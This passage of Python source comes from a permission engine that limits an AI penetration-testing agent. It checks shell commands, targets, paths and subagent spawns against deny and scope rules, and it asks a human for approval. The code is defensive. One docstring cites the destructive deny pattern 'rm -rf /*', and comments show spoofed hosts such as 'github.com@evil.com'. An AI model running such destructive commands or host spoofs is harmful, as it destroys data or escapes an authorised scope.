			# If most restrictive is "ask", attach the full command so prompt_shell fires
			if most_restrictive and most_restrictive.decision == "ask":
				most_restrictive.shell_command = command
			return most_restrictive or PermissionResult(decision="deny", reason="Empty command")
		elif action_type in ("task", "workflow"):
			name = action.get("name", "")
			return self._check_value(action_type, name)
		# Auto-allow is sourced from the tool registry (`tool.auto_allow`), the single
		# source of truth — not a hand-synced tuple here (that drift is what rotted the
		# add_vuln_poc rename). Auto-allowed actions are control/meta (`subagent`/`stop`/
		# `change_mode` only steer the loop; a subagent's own actions + targets are
		# guardrail-checked inside its run and by the target layer below) and finding
		# reads/writes (`query`/`add_finding`/`mark_vuln_*`/`update_finding` only read or
		# $set-update an EXISTING workspace finding — no scope widening). The target layer
		# below still scope-checks any `targets` these carry.
		from secator.ai.tools import TOOLS_BY_ACTION
		tool = TOOLS_BY_ACTION.get(action_type)
		if tool is not None and tool.auto_allow:
			# Don't let an injected add_finding silently mint a scope-widening target finding.
			# Deny (fail-closed) rather than "ask": there is no add_finding prompt layer, so an
			# "ask" here isn't surfaceable — it would just spin the prompt loop until it denies
			# anyway. A human adds a target through a client/mandates, not via the AI's add_finding.
			if action_type == "add_finding" and _is_privileged_finding_type(action):
				ftype = str(action.get("_type", "")).strip().lower()
				return PermissionResult(
					decision="deny",
					reason=f"add_finding of scope-sensitive type '{ftype}' is not allowed from the AI",
				)
			return PermissionResult(decision="allow", reason=f"{action_type} is always allowed")
		return PermissionResult(decision="deny", reason=f"Unknown action type: {action_type}")

	def _match_shell_command_deny(self, tokens: List[str]) -> str:
		"""Return a multi-word shell deny pattern (e.g. "rm -rf /*") hit by these tokens, else ""."""
		cmd_str = ' '.join(tokens)
		for rt, patterns in self.rules["deny"]:
			if rt != "shell":
				continue
			for pattern in patterns:
				if ' ' not in pattern:
					continue  # single-token denies are handled by name in _check_value
				if _match_command_glob(cmd_str, pattern):
					return pattern
		return ""

	def _check_value(self, rule_type: str, value: str, isolated_shell: bool = False) -> PermissionResult:
		"""Check a single value. Order: deny > allow > ask > deny.

		For target rules, URL values are also checked by their host and host:port
		components so that approving 'example.com:8080' covers all URLs under it.
		"""
		# Targets are checked in the SAME canonical form the prompt showed and the
		# approval rules were built from (see normalize_target).
		if rule_type == "target":
			value = normalize_target(value)
		# Build list of values to check (original + URL components for targets)
		values_to_check = [value]
		if rule_type == "target" and not value.startswith(('http://', 'https://')):
			# A `host:port` / `[v6]:port` target (e.g. from `redis://10.0.0.5:6379`) is also
			# checked by its canonical spelling and its host, as URLs are below: a rule on the
			# host covers its ports and spellings, and a deny on the host still wins.
			values_to_check.extend(_authority_check_values(value))
		if rule_type == "target" and value.startswith(('http://', 'https://')):
			from urllib.parse import urlparse
			from secator.scope import target_host
			# Clean trailing shell/sentence delimiters first — a URL lifted from a shell
			# command keeps them (`proxy_pass http://127.0.0.1:8080;` -> port "8080;"), which
			# both makes urlparse(...).port raise AND, left raw, makes host_in_scope treat the
			# string as a non-network item it ALLOWS — leaking an out-of-scope host. So scope
			# the parsed host(s), and keep the URL itself ONLY when it is a real network target
			# (so a path-scoped URL entry can still match it); an unparseable URL is dropped.
			cleaned = _strip_trailing_delims(value)
			# hostname and port are read SEPARATELY: `.port` raises ValueError on a
			# non-numeric/out-of-range port (`http://h:8o/`) while `.hostname` is still
			# well-defined. Reading both in one try dropped the valid host too, so an
			# in-scope host was denied as "Unparseable target". Keep the host for scoping;
			# only the malformed port is discarded.
			host = port = None
			try:
				parsed = urlparse(cleaned)
				host = parsed.hostname
			except ValueError:
				parsed = None
			if parsed is not None:
				try:
					port = parsed.port
				except ValueError:
					port = None
			values_to_check = [cleaned] if target_host(cleaned) else []
			if host:
				values_to_check.append(host)
				if port:
					values_to_check.append(f"{host}:{port}")
			if not values_to_check:
				# A URL we cannot resolve to any host must never fall through as a
				# "non-network" value (which would be allowed) — deny it (fail-safe).
				return PermissionResult(decision="deny", reason=f"Unparseable target: {value}")

		# Top precedence for targets: code-hosting / PoC-source hosts are always allowed,
		# ahead of every deny/scope layer below (config deny, mandate out_of_scope, and
		# scope_hard_deny). GitHub et al. are tooling, not a pentest target, so scope must
		# never block a PoC clone or raw-file fetch. Host-based, so a userinfo spoof like
		# `github.com@evil.com` (host = evil.com) is NOT covered and still scoped normally.
		if rule_type == "target":
			for v in values_to_check:
				if _is_always_allowed_host(v):
					return PermissionResult(decision="allow", reason=f"Always-allowed code-hosting host: target({v})")

		for rt, patterns in self.rules["deny"]:
			if rt == rule_type:
				for v in values_to_check:
					if match_rule(v, patterns):
						return PermissionResult(decision="deny", reason=f"Denied by rule: {rule_type}({v})")

		# Mandate out_of_scope deny — checked after the config deny loop above (both
		# deny, so order is immaterial) and BEFORE the in_scope allow below so DENY
		# WINS: a target in both a mandate's allow and deny scope is denied. Same
		# host_in_scope every runner uses (deny-wins / fail-closed).
		if rule_type == "target" and self.out_of_scope:
			for v in values_to_check:
				if not host_in_scope(v, [], self.out_of_scope):
					# Structured deny: machine-readable reason + the offending target so a
					# clients/CLI can render "Target X is not in the allowed scope" and attach an action.
					return PermissionResult(decision="deny", reason="out_of_scope", targets=[v])

		# Isolated shell loopback — checked AFTER both deny layers (a config deny rule or an
		# out_of_scope entry on loopback still wins) and BEFORE in_scope / scope_hard_deny /
		# the interactive ask. An isolated run_shell executes inside its own sandbox
		# container, whose loopback is that container's, not the worker's: a PoC lab the
		# agent stood up there is reachable only from inside it, so connecting to it is not
		# network egress. Restricted to shell actions (task/workflow/subagent run on the
		# worker, where loopback IS the worker) and to a sandbox with its own network
		# namespace (`--network host` / `container:<x>` share someone else's loopback).
		if (rule_type == "target" and isolated_shell and _sandbox_has_private_loopback()
				and _is_loopback_target(value)):
			return PermissionResult(decision="allow", reason=f"isolated: sandbox loopback target({value})")

		# Mandate in_scope allow — checked AFTER both deny loops (config deny + the
		# out_of_scope deny above still win) but before config/runtime allow rules.
		# A target outside a non-empty in_scope falls through to the config/runtime
		# rules + the interactive ask, preserving the CLI approve path. Empty scope
		# (CLI default) skips this entirely.
		if rule_type == "target" and self.in_scope:
			for v in values_to_check:
				if not v.startswith(_EXPANSION_MARKER) and host_in_scope(v, self.in_scope, self.out_of_scope):
					return PermissionResult(decision="allow", reason=f"In scope: target({v})")
			# Out of a defined in_scope. With scope_hard_deny (cloud), deny outright
			# — structured: machine-readable reason + the offending target — BEFORE the
			# interactive `ask` rules below (there is a catch-all `ask: target(*)`, so a
			# hard-deny placed only in the default-deny path never fires). The model then
			# retries an in-scope target. Flag off (CLI default) falls through to the ask
			# so a human can still approve on the terminal.
			from secator.config import CONFIG
			if CONFIG.security.scope_hard_deny:
				return PermissionResult(decision="deny", reason="out_of_scope", targets=[value])

		for rt, patterns in self.rules["allow"]:
			if rt == rule_type:
				for v in values_to_check:
					if match_rule(v, patterns):
						return PermissionResult(decision="allow", reason=f"Allowed by rule: {rule_type}({v})")
		for rt, patterns in self._runtime_rules():
			if rt == rule_type:
				for v in values_to_check:
					if match_rule(v, patterns):
						return PermissionResult(decision="allow", reason=f"Allowed by runtime rule: {rule_type}({v})")

		for rt, patterns in self.rules["ask"]:
			if rt == rule_type:
				for v in values_to_check:
					if match_rule(v, patterns):
						return PermissionResult(decision="ask", reason=f"Ask for: {rule_type}({value})")

		return PermissionResult(decision="deny", reason=f"No rule for {rule_type}({value})")

	def _check_values(self, rule_type: str, values: List[str], isolated_shell: bool = False) -> PermissionResult:
		"""Check multiple values, return the most restrictive result."""
		ask_targets = []
		for value in values:
			result = self._check_value(rule_type, value, isolated_shell=isolated_shell)
			if result.decision == "deny":
				# "No rule for" default deny → ask user instead of blocking. The
				# scope_hard_deny short-circuit lives in _check_value now (it must beat
				# the catch-all `ask: target(*)` rule), and returns an explicit
				# out_of_scope deny that falls through the `else` below.
				if _is_default_deny(result):
					ask_targets.append(value)
				else:
					return result  # Explicit deny rule (incl. out_of_scope): block
			if result.decision == "ask":
				ask_targets.append(value)
		if ask_targets:
			return PermissionResult(
				decision="ask",
				reason=f"Unknown {rule_type}(s): {', '.join(ask_targets)}",
				targets=ask_targets
			)
		return PermissionResult(decision="allow")

	def _extract_targets(self, action: Dict) -> List[str]:
		"""Extract network targets from an action for validation.

		File paths are excluded — they are validated separately via read/write rules.
		"""
		action_type = action.get("action", "")
		if action_type == "shell":
			return extract_command_targets(action.get("command", ""))
		elif action_type in ("task", "workflow", "subagent"):
			# task/workflow/subagent all carry a `targets` list — scope-check them (a
			# subagent's targets are enforced at spawn, in addition to its child actions
			# being guardrail-checked inside its own run). Filter out file paths / non-network.
			return [t for t in action.get("targets", []) if _is_network_target(t) and not _is_file_path(t)]
		return []

	def add_runtime_allow(self, rules: List[str]) -> None:
		"""Add rules to the runtime allow list (session-scoped)."""
		for rule_str in rules:
			rule_type, patterns = parse_rule(rule_str)
			self.runtime_allow.append((rule_type, patterns))
			self._granted_rules.append(rule_str)

	def live_runtime_allow(self) -> List[str]:
		"""The live list of rule strings granted to this engine, for a subagent to inherit.

		Handed to an in-process child by reference, so a grant the user makes here after the
		spawn applies to the child too. A child dispatched to a worker gets a copy (snapshot).
		"""
		return self._granted_rules

	def inherit_runtime_allow(self, rules) -> None:
		"""Read the parent's granted rules (``live_runtime_allow``) on every check, by reference.

		The list is only read, never written: a child can't grant its parent anything.
		"""
		if isinstance(rules, list):
			self.inherited_allow = rules

	def envelope(self) -> Dict[str, Dict[str, List[str]]]:
		"""What this engine allows and denies without asking, by rule type.

		``{"allow": {type: [patterns]}, "deny": {type: [patterns]}}`` over the config rules,
		this engine's runtime grants and the ones inherited from its parent (deduped, in order).
		Used to tell a subagent what it can do before it tries.
		"""
		out = {"allow": {}, "deny": {}}
		for category, rules in (("allow", self.rules["allow"] + self._runtime_rules()), ("deny", self.rules["deny"])):
			for rt, patterns in rules:
				values = out[category].setdefault(rt, [])
				values.extend(p for p in patterns if p and p not in values)
		return out

	def export_runtime_allow(self) -> List[str]:
		"""Serialize the runtime allow-list back to `type(p1,p2)` rule strings.

		Round-trips through add_runtime_allow so a subagent can inherit the
		human-approved allowances granted to its parent (it runs non-interactively
		and can never surface its own `ask` prompt).
		"""
		return [f"{rt}({','.join(patterns)})" for rt, patterns in self.runtime_allow]

	def prompt_target(self, target: str, interactive: bool = True, command: str = "") -> str:
		"""Show interactive prompt for an unknown target.

		Args:
			target: The target string that needs approval
			interactive: If False, auto-deny without prompting
			command: The shell command triggering this prompt (for display)

		Returns:
			'allow' or 'deny'
		"""
		choices = build_target_choices(target)
		selected_indices = self._show_target_menu(target, choices, command=command, interactive=interactive)

		if selected_indices is None:
			return "deny"

		all_rules = []
		for idx in selected_indices:
			if idx < len(choices):
				choice = choices[idx]
				if not choice["rules"]:  # Deny choice
					return "deny"
				all_rules.extend(choice["rules"])

		if not all_rules:
			return "deny"

		unique_rules = list(dict.fromkeys(all_rules))
		self.add_runtime_allow(unique_rules)
		return "allow"

	def prompt_path(self, path: str, access_type: str = "read", interactive: bool = True, command: str = "") -> str:
		"""Show interactive prompt for a path access request.

		Args:
			path: The file path that needs approval
			access_type: 'read' or 'write'
			interactive: If False, auto-deny without prompting
			command: The shell command triggering this prompt (for display)

		Returns:
			'allow' or 'deny'
		"""
		action_label = "Read from" if access_type == "read" else "Write to"
		parent = '/'.join(path.split('/')[:-1]) if '/' in path else path
		options = [
			{"label": f"Allow {access_type}({path})"},
			{"label": f"Allow {access_type}({parent}/*)"},
			{"label": "Deny (block this action)"},
		]
		idx = self._show_menu(
			f"{action_label} {path} requires approval.",
			options,
			description=command,
			interactive=interactive,
		)

		if idx is None:
			return "deny"

		if idx == 2:  # Deny
			return "deny"
		elif idx == 0:  # Exact path
			self.add_runtime_allow([f"{access_type}({path})"])
		elif idx == 1:  # Parent directory glob (also allow the parent itself)
			self.add_runtime_allow([f"{access_type}({parent}/*)", f"{access_type}({parent})"])
		return "allow"

	def prompt_shell(self, command: str, reason: str = "", interactive: bool = True) -> str:
		"""Show interactive prompt for a shell command that needs approval.

		Args:
			command: The full shell command to approve
			reason: Why approval is needed
			interactive: If False, auto-deny without prompting

		Returns:
			'allow' or 'deny'
		"""
		# Extract command names; use the unmatched one(s) from reason for option 2
		cmd_names = _extract_cmd_names(command)
		# Parse unmatched commands from reason like "No rule for command(s): ./terrapin-scanner, foo"
		unmatched_cmd = None
		if reason and "No rule for command(s):" in reason:
			unmatched_str = reason.split("No rule for command(s):")[1].strip()
			unmatched_cmd = unmatched_str.split(",")[0].strip()
		prompt_cmd = unmatched_cmd or (cmd_names[0] if cmd_names else command.split()[0] if command.split() else "unknown")

		options = [
			{"label": "Allow this command"},
			{"label": f"Allow all '{prompt_cmd}' commands"},
			{"label": "Deny (block this action)"},
		]
		title = reason or "Shell command requires approval"
		idx = self._show_menu(
			title,
			options,
			description=f"[gray42]{command}[/gray42]",
			interactive=interactive,
		)

		if idx is None:
			return "deny"

		if idx == 0:  # Allow ONLY this invocation — no rule added, next call re-prompts
			return "allow"
		elif idx == 1:  # Allow all commands with this name
			self.add_runtime_allow([f"shell({prompt_cmd})"])
			return "allow"
		return "deny"

	def _show_target_menu(
		self, target: str, choices: List[Dict], command: str = "", interactive: bool = True
	) -> Optional[List[int]]:
		"""Show interactive menu. Separated for testability.

		Args:
			target: The target being prompted about
			choices: List of choice dicts from build_target_choices
			command: The shell command triggering this prompt (for display)
			interactive: If False, auto-deny without prompting

		Returns:
			List of selected indices, or None if cancelled
		"""
		options = [{"label": choice["label"]} for choice in choices]
		idx = self._show_menu(
			f"Target {target} is not in allowed targets. Add it?",
			options,
			description=command,
			interactive=interactive,
		)

		if idx is None:
			return None
		return [idx]

	def _show_menu(
		self, title: str, options: List[Dict], description: str = "", interactive: bool = True
	) -> Optional[int]:
		"""Shared interactive-menu scaffold used by prompt_path/prompt_shell/_show_target_menu.

		Args:
			title: Menu title/prompt text
			options: List of {"label": ...} option dicts
			description: Extra context shown below the title (e.g. the shell command)
			interactive: If False, auto-deny (return None) without prompting

		Returns:
			The selected index, or None if not interactive or the user cancelled.
		"""
		if not interactive:
			return None

		from secator.rich import InteractiveMenu

		result = InteractiveMenu(title, options, description=description).show()
		if result is None:
			return None

		idx, _ = result
		return idx


# Appended to a denial when an `ask` could not be put to anyone (non-interactive backend,
# e.g. a subagent), for the model to read.
UNANSWERED_ASK = "needs user approval, but no user can answer in this non-interactive run"


class UnansweredDenial(str):
	"""A denial only because an `ask` could not be put to anyone: told apart from a hard deny
	(a deny rule or the scope) by its type, never by its text (which can carry model input)."""


# What a subagent may declare in run_subagent `commands`: plain binary names (no path, glob,
# argument or rule syntax, so a declared name can never widen into a pattern).
_SUBAGENT_COMMAND_RE = re.compile(r'^[A-Za-z0-9][A-Za-z0-9._+-]{0,63}$')
# Characters a target approved at spawn must not carry: rule syntax and glob wildcards.
_SUBAGENT_TARGET_FORBIDDEN_RE = re.compile(r'[\s*?,(){}\[\]]')
# ... except the brackets of an IPv6 authority (`[::1]:445`).
_BRACKETED_IPV6_RE = re.compile(r'^\[[0-9A-Fa-f:.]+\](:\d+)?$')


def check_guardrails_sync(action: Dict, ctx: "ActionContext") -> Tuple[Optional[str], List]:
	"""Non-generator wrapper for check_guardrails.

	Collects yielded items (warnings, pending prompts) and returns (denial, items).
	Use from non-generator callers (tests, simple scripts).
	"""
	gen = check_guardrails(action, ctx)
	items = []
	try:
		while True:
			items.append(next(gen))
	except StopIteration as e:
		return e.value, items


def _ask_and_check(ctx: "ActionContext", is_remote: bool, question: str, permission_type: str,
					value: str, deny_message: str, command: Optional[str] = None,
					reason: Optional[str] = None):
	"""Ask the user/backend to approve one "ask" guardrail layer (shell/target/path).

	Builds the common ask_kwargs, emits the remote pending-prompt (if any), then
	calls ``ctx.backend.ask_user()`` and checks approval. This is a generator so a
	remote backend's pending prompt can be yielded up through the caller's
	``yield from``. Returns ``None`` if approved, else ``deny_message``.
	"""
	from secator.ai.utils import _is_approved

	ask_kwargs = dict(
		question=question,
		choices=["allow", "allow_all", "deny"],
		session_id=ctx.session_id,
		prompt_type="permission",
		permission_type=permission_type,
		value=value,
		engine=ctx.permission_engine,
		# unique id per prompt so its remote poll matches only its own answer
		prompt_uuid=str(uuid.uuid4()),
	)
	if command is not None:
		ask_kwargs["command"] = command
	if reason is not None:
		ask_kwargs["reason"] = reason
	if is_remote:
		yield ctx.backend.build_pending_prompt(**ask_kwargs)
	response = ctx.backend.ask_user(**ask_kwargs) if ctx.backend else None
	if not _is_approved(response):
		if getattr(ctx.backend, "interactive", True) is False:
			return UnansweredDenial(f"{deny_message} ({UNANSWERED_ASK})")
		return deny_message
	return None


def _subagent_preflight(action: Dict, ctx: "ActionContext", result, is_remote: bool):
	"""Ask the user ONCE for what a subagent declared it will use, before it is spawned.

	A subagent runs non-interactively: an `ask` there can never be answered and is denied.
	So the shell commands it declares (``commands``) and its ``targets`` that would need
	approval are put to the user in one prompt here. Approved, they become runtime allow
	rules for THAT child only (``ctx.subagent_grants``, read at spawn); this run's own
	engine is unchanged. Denied, the subagent is not spawned. Deny rules and scope still
	win: an explicitly denied command refuses the spawn, and the child re-checks every
	action against its own engine. Nothing is asked for what the engine already allows
	(incl. any shell command in an isolated run).

	Generator (yields a remote pending prompt). Returns a denial string or None.
	"""
	from urllib.parse import urlparse
	engine = ctx.permission_engine
	# Only an approval made in THIS check may reach this child: drop anything left under its id.
	tool_call_id = action.get("tool_call_id")
	ctx.subagent_grants.pop(tool_call_id, None)
	commands = action.get("commands") or []
	if isinstance(commands, str):
		commands = [commands]
	if not isinstance(commands, list):
		return "Subagent spawn denied: `commands` must be a list of command names (e.g. [\"nmap\", \"curl\"])."
	commands = list(dict.fromkeys(str(c).strip() for c in commands if str(c).strip()))
	invalid = [c for c in commands if not _SUBAGENT_COMMAND_RE.match(c)]
	if invalid:
		return (f"Subagent spawn denied: invalid command name(s) {', '.join(invalid)}. Declare plain "
		        f"binary names (e.g. nmap, curl): no paths, wildcards or arguments.")
	need_commands, denied_commands = [], []
	if not engine.isolated:  # in the sandbox any shell command is allowed: nothing to ask
		for name in commands:
			check = engine._check_value("shell", name)
			if engine._match_shell_command_deny([name]) or (check.decision == "deny" and not _is_default_deny(check)):
				denied_commands.append(name)
			elif check.decision != "allow":
				need_commands.append(name)
	if denied_commands:
		return (f"Subagent spawn denied: command(s) {', '.join(denied_commands)} are always denied by the "
		        f"guardrails. Remove them from `commands` and plan the subagent's work without them.")
	# A URL is approved as its host (what its checks also match), shown as such in the prompt:
	# an exact rule, never a prefix glob that would also match `<host>.attacker.net`.
	need_targets = []
	for target in (result.targets or []) if result.decision == "ask" else []:
		target = normalize_target(str(target))
		if target.startswith(("http://", "https://")):
			try:
				target = urlparse(target).hostname or target
			except ValueError:
				pass
		if target not in need_targets:
			need_targets.append(target)
	bad_targets = [t for t in need_targets
	               if _SUBAGENT_TARGET_FORBIDDEN_RE.search(t) and not _BRACKETED_IPV6_RE.match(t)]
	if bad_targets:
		return f"Subagent spawn denied: target(s) {', '.join(bad_targets)} can't be approved (wildcards or rule syntax)."
	if not need_commands and not need_targets:
		return None
	if getattr(ctx.backend, "interactive", False) is not True:
		# Nobody to ask. An unapproved target would be denied to the child anyway: refuse
		# the spawn. Unapproved commands are only listed as denied in the child's prompt.
		if need_targets:
			return UnansweredDenial(f"Subagent spawn denied: target(s) {', '.join(need_targets)} {UNANSWERED_ASK}")
		return None
	if not tool_call_id:  # nowhere to keep the approval for this child
		return "Subagent spawn denied: this call has no id to attach the user's approval to."
	label = action.get("description") or str(action.get("objective") or "")[:60] or "subagent"
	if need_commands:
		question = f"Subagent '{label}' will run: {', '.join(need_commands)}"
		question += f" on {', '.join(need_targets)}" if need_targets else ""
	else:
		question = f"Subagent '{label}' will target: {', '.join(need_targets)}"
	question += ". Allow?"
	asked = []
	if need_commands:
		asked.append(f"command(s) {', '.join(need_commands)}")
	if need_targets:
		asked.append(f"target(s) {', '.join(need_targets)}")
	denial = yield from _ask_and_check(
		ctx, is_remote,
		question=question,
		permission_type="subagent",
		value="; ".join(asked),
		deny_message=(f"Subagent not spawned: the user did not approve its {' and '.join(asked)}. "
		              f"Do the work without them, or ask the user."),
	)
	if denial:
		return denial
	rules = [f"shell({','.join(need_commands)})"] if need_commands else []
	rules += [f"target({target})" for target in need_targets]
	ctx.subagent_grants[tool_call_id] = rules
	return None


def check_guardrails(action: Dict, ctx: "ActionContext"):
	"""Check action against guardrails before dispatching.

	Generator that yields Warning and pending Ai items (for remote backends).
	Returns denial_reason (str or None) via generator return.

	Use from generators: denial = yield from check_guardrails(action, ctx)
	Use from regular code: denial, items = check_guardrails_sync(action, ctx)
	"""
	from secator.ai.interactivity import RemoteBackend
	from secator.ai.utils import _build_action_display

	if ctx.permission_engine is None:
		return None

	# The engine is THE decision point: it returns the final verdict already accounting
	# for isolation and any checker fault (see PermissionEngine.check_action). We only act
	# on allow/deny/ask here — no post-processing of the verdict.
	result = ctx.permission_engine.check_action(action)
	if result.decision == "deny":
		# Out-of-scope denials carry the target + a machine-readable reason so clients/CLI
		# can render a clear "Target X is not in the allowed scope" message (and the model
		# can retry an in-scope target) rather than a bare reason code.
		if result.reason == "out_of_scope" and result.targets:
			return f"Target {result.targets[0]} is not in the allowed scope (reason: out_of_scope)"
		return f"Action denied by guardrails: {result.reason}"

	is_remote = isinstance(ctx.backend, RemoteBackend)

	# A subagent's spawn asks once for everything it declared (see _subagent_preflight).
	if action.get("action") == "subagent":
		return (yield from _subagent_preflight(action, ctx, result, is_remote))

	# Prompt loop: check_action returns the first unresolved "ask" layer (shell, then
	# targets, then paths); prompt via ctx.backend.ask_user() and re-check until resolved.
	max_rounds = 5
	rounds = 0
	while result.decision == "ask" and rounds < max_rounds:
		rounds += 1
		cmd_display = _build_action_display(action)

		# Handle shell command prompts (unknown commands or parse failures). Isolation is
		# already resolved by the engine (isolated shell never reaches here as an ask), so
		# this is purely the interactive/remote approval path.
		if result.shell_command:
			parse_failed = "Could not parse" in (result.reason or "")
			denial = yield from _ask_and_check(
				ctx, is_remote,
				question=result.reason or "Shell command requires approval",
				permission_type="shell",
				value=result.shell_command,
				deny_message="Action denied: shell command not approved",
				command=result.shell_command,
				reason=result.reason,
			)
			if denial:
				return denial
			# Approved: mark the WHOLE command approved for this run so the re-check
			# below doesn't re-parse its sub-commands and re-prompt (one prompt, not
			# max_rounds). Hard-deny checks still apply on the next check_action.
			ctx.permission_engine.approved_shell_commands.add(result.shell_command.strip())
			if parse_failed:
				return None

		# Handle target prompts
		for target in result.targets:
			recheck = ctx.permission_engine._check_value("target", target)
			if recheck.decision == "allow":
				continue
			denial = yield from _ask_and_check(
				ctx, is_remote,
				question=f"Target {target} requires approval",
				permission_type="target",
				value=target,
				deny_message=f"Action denied: target {target} not approved",
				command=cmd_display,
			)
			if denial:
				return denial

		# Handle path prompts. Isolation is resolved by the engine (isolated path asks never
		# reach here), so this is purely the interactive/remote approval path.
		if result.paths:
			cmd = action.get("command", "")
			path_access_map = {p: a for p, a in detect_paths_with_access(cmd)}
			for path in result.paths:
				access_type = path_access_map.get(path, "read")
				denial = yield from _ask_and_check(
					ctx, is_remote,
					question=f"{access_type.capitalize()} access to {path} requires approval",
					permission_type=access_type,
					value=path,
					deny_message=f"Action denied: {access_type} access to {path} not approved",
					command=cmd_display,
				)
				if denial:
					return denial

		# Re-check to see if more layers need prompting
		result = ctx.permission_engine.check_action(action)
		if result.decision == "deny":
			return f"Action denied after prompt: {result.reason}"

	# fail closed: prompts exhausted with the decision still unresolved -> block
	if result.decision == "ask":
		return f"Action denied: guardrail check unresolved after {max_rounds} prompts"

	return None
